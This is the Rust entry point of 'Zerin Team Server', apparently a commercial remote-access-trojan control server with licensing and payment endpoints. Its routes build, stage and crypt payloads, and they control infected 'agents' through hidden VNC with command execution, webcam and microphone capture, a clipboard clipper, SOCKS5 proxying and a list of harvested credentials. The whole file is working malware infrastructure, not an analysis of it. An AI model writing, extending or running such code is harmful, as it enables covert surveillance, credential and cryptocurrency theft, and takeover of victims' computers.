mod agents;
mod api;
mod builder;
mod config;
mod crypter;
mod crypto;
mod db;
mod events;
mod license;
mod listeners;
mod payments;
mod polymorph;
mod protocol;
mod socks5;
mod state;
mod tasks;
mod vnc;
mod wire;

use axum::{
    extract::{DefaultBodyLimit, Request},
    http::{Method, header::HeaderName},
    middleware::{self, Next},
    response::Response,
    routing::{delete, get, post},
    Router,
};
use sqlx::postgres::PgPoolOptions;
use std::sync::Arc;
use tower_http::cors::{AllowOrigin, Any, CorsLayer};
use tower_http::services::{ServeDir, ServeFile};
use tracing::{error, info};
use tracing_subscriber::EnvFilter;

use api::auth::{DbPool, JwtSecret};
use config::ServerConfig;
use crypto::ServerKeyPair;
use state::AppState;

/// Middleware that injects security headers into every response.
async fn security_headers_middleware(req: Request, next: Next) -> Response {
    let is_api = req.uri().path().starts_with("/api/");
    let mut response = next.run(req).await;
    let headers = response.headers_mut();
    headers.insert(
        HeaderName::from_static("x-content-type-options"),
        "nosniff".parse().unwrap(),
    );
    headers.insert(
        HeaderName::from_static("x-frame-options"),
        "DENY".parse().unwrap(),
    );
    // X-XSS-Protection: 0 is the modern recommendation — the legacy filter
    // can itself introduce XSS in some browsers.
    headers.insert(
        HeaderName::from_static("x-xss-protection"),
        "0".parse().unwrap(),
    );
    headers.insert(
        HeaderName::from_static("referrer-policy"),
        "strict-origin-when-cross-origin".parse().unwrap(),
    );
    headers.insert(
        HeaderName::from_static("strict-transport-security"),
        "max-age=31536000; includeSubDomains".parse().unwrap(),
    );
    headers.insert(
        HeaderName::from_static("content-security-policy"),
        "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline' https://fonts.googleapis.com; font-src 'self' https://fonts.gstatic.com; img-src 'self' data: blob:; connect-src 'self' wss: ws:; frame-ancestors 'none'".parse().unwrap(),
    );
    headers.insert(
        HeaderName::from_static("permissions-policy"),
        "camera=(), microphone=(), geolocation=()".parse().unwrap(),
    );
    // Prevent caching of API responses containing sensitive data
    if is_api {
        headers.insert(
            HeaderName::from_static("cache-control"),
            "no-store, no-cache, must-revalidate".parse().unwrap(),
        );
        headers.insert(
            HeaderName::from_static("pragma"),
            "no-cache".parse().unwrap(),
        );
    }
    response
}

#[tokio::main]
async fn main() -> anyhow::Result<()> {
    // ── CLI: --generate-key <duration> ───────────────────────────────────
    let args: Vec<String> = std::env::args().collect();
    if args.len() >= 3 && args[1] == "--generate-key" {
        // Use ZERIN_LICENSE_SECRET if set, otherwise derive from JWT secret
        let license_secret = if let Ok(v) = std::env::var("ZERIN_LICENSE_SECRET") {
            v
        } else {
            let jwt_secret = std::env::var("ZERIN_JWT_SECRET")
                .unwrap_or_else(|_| {
                    eprintln!("ZERIN_JWT_SECRET or ZERIN_LICENSE_SECRET must be set to generate keys");
                    std::process::exit(1);
                });
            config::derive_license_secret(&jwt_secret)
        };
        let duration_secs = license::parse_duration(&args[2]).unwrap_or_else(|e| {
            eprintln!("Invalid duration '{}': {}", args[2], e);
            std::process::exit(1);
        });
        let key = license::generate_license_key(&license_secret, duration_secs);
        println!("{}", key);
        return Ok(());
    }

    // ── Logging ──────────────────────────────────────────────────────────
    tracing_subscriber::fmt()
        .with_env_filter(
            EnvFilter::try_from_default_env().unwrap_or_else(|_| EnvFilter::new("info")),
        )
        .with_target(true)
        .with_thread_ids(true)
        .init();

    info!("Zerin Team Server v{}", env!("CARGO_PKG_VERSION"));

    // ── Configuration ────────────────────────────────────────────────────
    let config = ServerConfig::from_env();
    info!(
        api_bind = %config.api_bind,
        listener_bind = %config.listener_bind,
        listener_host = %config.listener_host,
        db_url = %config.db_url.split('@').last().unwrap_or("***"),
        "Configuration loaded"
    );

    // ── Database ─────────────────────────────────────────────────────────
    let pool = PgPoolOptions::new()
        .max_connections(50)
        .connect(&config.db_url)
        .await?;
    info!("Connected to PostgreSQL database");

    db::initialize_database(&pool).await?;

    // ── Bootstrap default operator ───────────────────────────────────────
    // Pre-hash with SHA-256 to match client-side hashing, then Argon2id.
    let pre_hash = {
        use sha2::{Digest, Sha256};
        let hash = Sha256::digest(config.default_operator_pass.as_bytes());
        hash.iter().map(|b| format!("{:02x}", b)).collect::<String>()
    };
    let default_pass_hash = api::routes::hash_password(&pre_hash);
    db::queries::create_operator(&pool, &config.default_operator_user, &default_pass_hash, "admin").await?;
    info!(
        operator = %config.default_operator_user,
        "Default operator ensured in database"
    );

    // ── JWT secret enforcement ────────────────────────────────────────────
    // The default is no longer used (config.rs generates a random secret if
    // ZERIN_JWT_SECRET is not set). But if someone explicitly sets the env
    // var to the old insecure default, refuse to start in non-debug contexts.
    if config.jwt_secret == "zerin-default-jwt-secret-change-in-production" {
        let is_debug = std::env::var("ZERIN_DEBUG").unwrap_or_default() == "1";
        if !is_debug {
            eprintln!("FATAL: JWT secret is set to the insecure default value.");
            eprintln!("       Set ZERIN_JWT_SECRET to a secure value, or unset it to auto-generate one.");
            std::process::exit(1);
        }
        tracing::warn!("Using default JWT secret — acceptable only because ZERIN_DEBUG=1");
    }

    // ── Server Key Pair ──────────────────────────────────────────────────
    let server_keypair = if config.keys_path.exists() {
        let data = std::fs::read(&config.keys_path)
            .map_err(|e| anyhow::anyhow!("Failed to read server keys file '{}': {}", config.keys_path.display(), e))?;
        if data.len() != 64 {
            anyhow::bail!("Server keys file '{}' has invalid size (expected 64 bytes, got {})", config.keys_path.display(), data.len());
        }
        let mut buf = [0u8; 64];
        buf.copy_from_slice(&data);
        let kp = ServerKeyPair::from_bytes(&buf);
        info!(path = %config.keys_path.display(), "Server X25519 key pair loaded from file");
        kp
    } else {
        let kp = ServerKeyPair::generate();
        std::fs::write(&config.keys_path, kp.to_bytes())
            .map_err(|e| anyhow::anyhow!("Failed to write server keys file '{}': {}", config.keys_path.display(), e))?;
        // NOTE: On Windows we cannot easily set Unix-style file permissions
        // (e.g. chmod 600). The file is created with default ACLs.
        eprintln!("WARNING: {} created — restrict access manually on shared systems", config.keys_path.display());
        info!(path = %config.keys_path.display(), "Server X25519 key pair generated and saved to file");
        kp
    };

    // ── Application State ────────────────────────────────────────────────
    let state = Arc::new(AppState::new(config.clone(), pool, server_keypair));

    // ── Load agents from DB into memory ───────────────────────────────
    state.agents.load_from_db(&state.db).await;

    // ── Background: Agent Reaper ─────────────────────────────────────────
    {
        let reaper_state = state.clone();
        let interval_secs = config.reaper_interval_secs;
        let stale_mult = config.stale_multiplier;
        let dead_mult = config.dead_multiplier;
        tokio::spawn(async move {
            let mut ticker =
                tokio::time::interval(std::time::Duration::from_secs(interval_secs));
            loop {
                ticker.tick().await;
                reaper_state
                    .agents
                    .reap(stale_mult, dead_mult, &reaper_state.event_bus)
                    .await;
            }
        });
        info!(
            interval_secs = interval_secs,
            "Agent reaper task started"
        );
    }

    // ── Background: Batched last_seen DB flusher ──────────────────────────
    {
        let flush_state = state.clone();
        tokio::spawn(async move {
            let mut ticker =
                tokio::time::interval(std::time::Duration::from_secs(5));
            loop {
                ticker.tick().await;
                flush_state.agents.flush_last_seen(&flush_state.db).await;
            }
        });
        info!("Agent last_seen batch flusher started (5s interval)");
    }

    // ── Background: Purge revoked license keys ─────────────────────────────
    {
        let purge_state = state.clone();
        tokio::spawn(async move {
            let mut ticker = tokio::time::interval(std::time::Duration::from_secs(30));
            loop {
                ticker.tick().await;
                match db::queries::purge_revoked_keys(&purge_state.db, 120).await {
                    Ok(n) if n > 0 => info!("Purged {} revoked license key(s)", n),
                    Err(e) => error!("Failed to purge revoked keys: {}", e),
                    _ => {}
                }
            }
        });
        info!("Revoked key purge task started (120s TTL, 30s check interval)");
    }

    // ── Background: Persist events to DB ─────────────────────────────────
    {
        let evt_state = state.clone();
        let mut rx = state.event_bus.subscribe();
        tokio::spawn(async move {
            loop {
                match rx.recv().await {
                    Ok(event) => {
                        if let Err(e) =
                            db::queries::insert_event(&evt_state.db, &event).await
                        {
                            error!("Failed to persist event to DB: {}", e);
                        }
                    }
                    Err(tokio::sync::broadcast::error::RecvError::Lagged(n)) => {
                        tracing::warn!("Event DB persister lagged by {} events", n);
                    }
                    Err(tokio::sync::broadcast::error::RecvError::Closed) => {
                        break;
                    }
                }
            }
        });
        info!("Event DB persistence task started");
    }

    // ── Operator API Router ──────────────────────────────────────────────
    let jwt_secret = config.jwt_secret.clone();
    let db_pool = state.db.clone();

    // Public routes (no auth required).
    let public_routes = Router::new()
        .route("/api/auth/login", post(api::routes::login))
        .route("/api/auth/register", post(api::routes::register))
        .route("/api/payments/create", post(api::payments::create_payment))
        .route("/api/payments/webhook", post(api::payments::payment_webhook))
        .route("/api/payments/:id/status", get(api::payments::payment_status))
        .route("/api/payloads/:id/stage", get(api::routes::stage_payload));

    // Debug endpoints are only registered when ZERIN_DEBUG=1.
    // They are placed behind the auth middleware so that only authenticated
    // operators can use them (prevents unauthenticated abuse).
    let debug_enabled = std::env::var("ZERIN_DEBUG").unwrap_or_default() == "1";
    if debug_enabled {
        tracing::warn!("Debug endpoints enabled (ZERIN_DEBUG=1) — do NOT use in production!");
    } else {
        info!("Debug endpoints disabled (set ZERIN_DEBUG=1 to enable)");
    }

    // Admin routes (JWT + admin role required).
    let jwt_secret_admin = config.jwt_secret.clone();
    let db_pool_admin = state.db.clone();
    let admin_routes = Router::new()
        .route("/api/admin/keys", get(api::admin::list_keys).post(api::admin::generate_key))
        .route("/api/admin/keys/:id/revoke", post(api::admin::revoke_key))
        .route("/api/admin/operators", get(api::admin::list_operators))
        .route("/api/admin/operators/:id/extend", post(api::admin::extend_operator_license))
        .route("/api/admin/operators/:id/tier", post(api::admin::set_operator_tier))
        .layer(middleware::from_fn(api::auth::admin_middleware))
        .layer(middleware::from_fn(move |mut req: Request, next: Next| {
            let secret = jwt_secret_admin.clone();
            let pool = db_pool_admin.clone();
            async move {
                req.extensions_mut().insert(JwtSecret(secret));
                req.extensions_mut().insert(DbPool(pool));
                api::auth::auth_middleware(req, next).await
            }
        }));

    // WebSocket routes (auth happens post-connection, not via middleware).
    let ws_routes = Router::new()
        .route("/api/ws", get(api::ws::ws_handler))
        .route("/api/vnc/:agent_id/ws", get(api::vnc::vnc_ws_handler))
        .route("/api/mic/:agent_id/ws", get(api::vnc::mic_ws_handler));

    // Protected routes (JWT required).
    let mut protected_routes = Router::new()
        .route("/api/auth/logout", post(api::routes::logout))
        .route("/api/agents", get(api::routes::list_agents))
        .route("/api/agents/:id", get(api::routes::get_agent).delete(api::routes::delete_agent))
        .route("/api/agents/:id/ban", post(api::routes::ban_agent))
        .route("/api/agents/:id/unban", post(api::routes::unban_agent))
        .route("/api/agents/:id/tasks", get(api::routes::get_agent_tasks).post(api::routes::create_task))
        .route("/api/agents/:id/tags", get(api::routes::get_agent_tags).put(api::routes::set_agent_tags))
        .route("/api/events", get(api::routes::get_events))
        .route("/api/listeners", get(api::routes::list_listeners).post(api::routes::create_listener))
        .route("/api/payloads", get(api::routes::list_payloads).post(api::routes::build_payload))
        .route("/api/payloads/:id/download", get(api::routes::download_payload))
        .route("/api/payloads/:id", delete(api::routes::delete_payload))
        .route("/api/agents/:id/vnc/start", post(api::vnc::start_vnc))
        .route("/api/agents/:id/vnc/stop", post(api::vnc::stop_vnc))
        .route("/api/agents/:id/hvnc/start", post(api::vnc::start_hvnc))
        .route("/api/agents/:id/hvnc/stop", post(api::vnc::stop_hvnc))
        .route("/api/agents/:id/hvnc/exec", post(api::vnc::hvnc_exec))
        .route("/api/agents/:id/webcam/start", post(api::vnc::start_webcam))
        .route("/api/agents/:id/webcam/stop", post(api::vnc::stop_webcam))
        .route("/api/agents/:id/mic/start", post(api::vnc::start_mic))
        .route("/api/agents/:id/mic/stop", post(api::vnc::stop_mic))
        .route("/api/agents/:id/chat", get(api::routes::get_chat).post(api::routes::send_chat))
        .route("/api/agents/:id/clipper", post(api::routes::clipper_action))
        .route("/api/agents/:id/socks5/start", post(api::socks5::start_socks5))
        .route("/api/agents/:id/socks5/stop", post(api::socks5::stop_socks5))
        .route("/api/agents/:id/socks5/status", get(api::socks5::socks5_status))
        .route("/api/server-info", get(api::routes::server_info))
        .route("/api/crypter/crypt", post(api::crypter::crypt_file))
        .route("/api/credentials", get(api::routes::list_credentials));

    // Debug endpoints behind auth — only registered when ZERIN_DEBUG=1.
    if debug_enabled {
        protected_routes = protected_routes
            .route("/api/debug/checkin", post(listeners::https::handle_debug_checkin))
            .route("/api/debug/beacon", post(listeners::https::handle_debug_beacon));
    }

    let protected_routes = protected_routes
        .layer(middleware::from_fn(move |mut req: Request, next: Next| {
            let secret = jwt_secret.clone();
            let pool = db_pool.clone();
            async move {
                req.extensions_mut().insert(JwtSecret(secret));
                req.extensions_mut().insert(DbPool(pool));
                api::auth::auth_middleware(req, next).await
            }
        }));

    let cors = {
        let methods = [
            Method::GET,
            Method::POST,
            Method::PUT,
            Method::DELETE,
            Method::OPTIONS,
        ];
        if let Ok(origins) = std::env::var("ZERIN_CORS_ORIGINS") {
            if origins.trim() == "*" {
                // Explicitly opted into permissive CORS.
                info!("CORS: allowing any origin (ZERIN_CORS_ORIGINS=*)");
                CorsLayer::new()
                    .allow_origin(AllowOrigin::any())
                    .allow_methods(methods)
                    .allow_headers(Any)
            } else {
                // Comma-separated list of allowed origins, e.g. "https://zerin.example.com,http://localhost:5173"
                let allowed: Vec<_> = origins
                    .split(',')
                    .filter_map(|s| s.trim().parse().ok())
                    .collect();
                info!(count = allowed.len(), "CORS: allowing configured origins");
                CorsLayer::new()
                    .allow_origin(AllowOrigin::list(allowed))
                    .allow_methods(methods)
                    .allow_headers(Any)
            }
        } else if config.web_root.is_some() {
            // Dashboard co-hosted on the same origin — same-origin requests
            // don't trigger CORS at all, so we use a restrictive default.
            // Only localhost dev origins are allowed for cross-origin access.
            // Set ZERIN_CORS_ORIGINS to open up if needed (e.g. reverse proxy).
            info!("CORS: restrictive (dashboard co-hosted, same-origin). Set ZERIN_CORS_ORIGINS to allow cross-origin.");
            CorsLayer::new()
                .allow_origin(AllowOrigin::list([
                    "http://localhost:5173".parse().unwrap(),
                    "http://localhost:3000".parse().unwrap(),
                    "http://127.0.0.1:5173".parse().unwrap(),
                ]))
                .allow_methods(methods)
                .allow_headers(Any)
        } else {
            // Fallback: localhost dev origins
            info!("CORS: allowing localhost dev origins only");
            CorsLayer::new()
                .allow_origin(AllowOrigin::list([
                    "http://localhost:5173".parse().unwrap(),
                    "http://localhost:3000".parse().unwrap(),
                    "http://127.0.0.1:5173".parse().unwrap(),
                ]))
                .allow_methods(methods)
                .allow_headers(Any)
        }
    };

    let mut api_app = Router::new()
        .merge(public_routes)
        .merge(ws_routes)
        .merge(admin_routes)
        .merge(protected_routes)
        .layer(DefaultBodyLimit::max(55 * 1024 * 1024)) // 55 MiB for crypter PE uploads + multipart overhead
        .layer(cors)
        .layer(middleware::from_fn(security_headers_middleware))
        .with_state(state.clone());

    // ── Static file serving for web dashboard ─────────────────────────
    if let Some(ref web_root) = config.web_root {
        if web_root.exists() {
            let index = web_root.join("index.html");
            let serve_dir = ServeDir::new(web_root).fallback(ServeFile::new(&index));
            api_app = api_app.fallback_service(serve_dir);
            info!(path = %web_root.display(), "Serving web dashboard");
        } else {
            tracing::warn!(path = %web_root.display(), "Web root directory not found, skipping static serving");
        }
    }

    // ── Start listeners ──────────────────────────────────────────────────
    let api_bind = config.api_bind.clone();

    // Spawn the agent HTTPS listener in a background task.
    let listener_state = state.clone();
    tokio::spawn(async move {
        if let Err(e) = listeners::start_https_listener(listener_state).await {
            error!("HTTPS agent listener failed: {}", e);
        }
    });

    // Start the operator API on the main task.
    info!(bind = %api_bind, "Starting Operator API");

    let api_listener = tokio::net::TcpListener::bind(&api_bind).await?;
    info!("Operator API listening on {}", api_bind);

    state.event_bus.emit(events::Event::new(
        "server_start",
        "",
        "",
        &format!("Zerin team server started — API on {}", api_bind),
        "info",
    ));

    axum::serve(
        api_listener,
        api_app.into_make_service_with_connect_info::<std::net::SocketAddr>(),
    )
    .await?;

    Ok(())
}
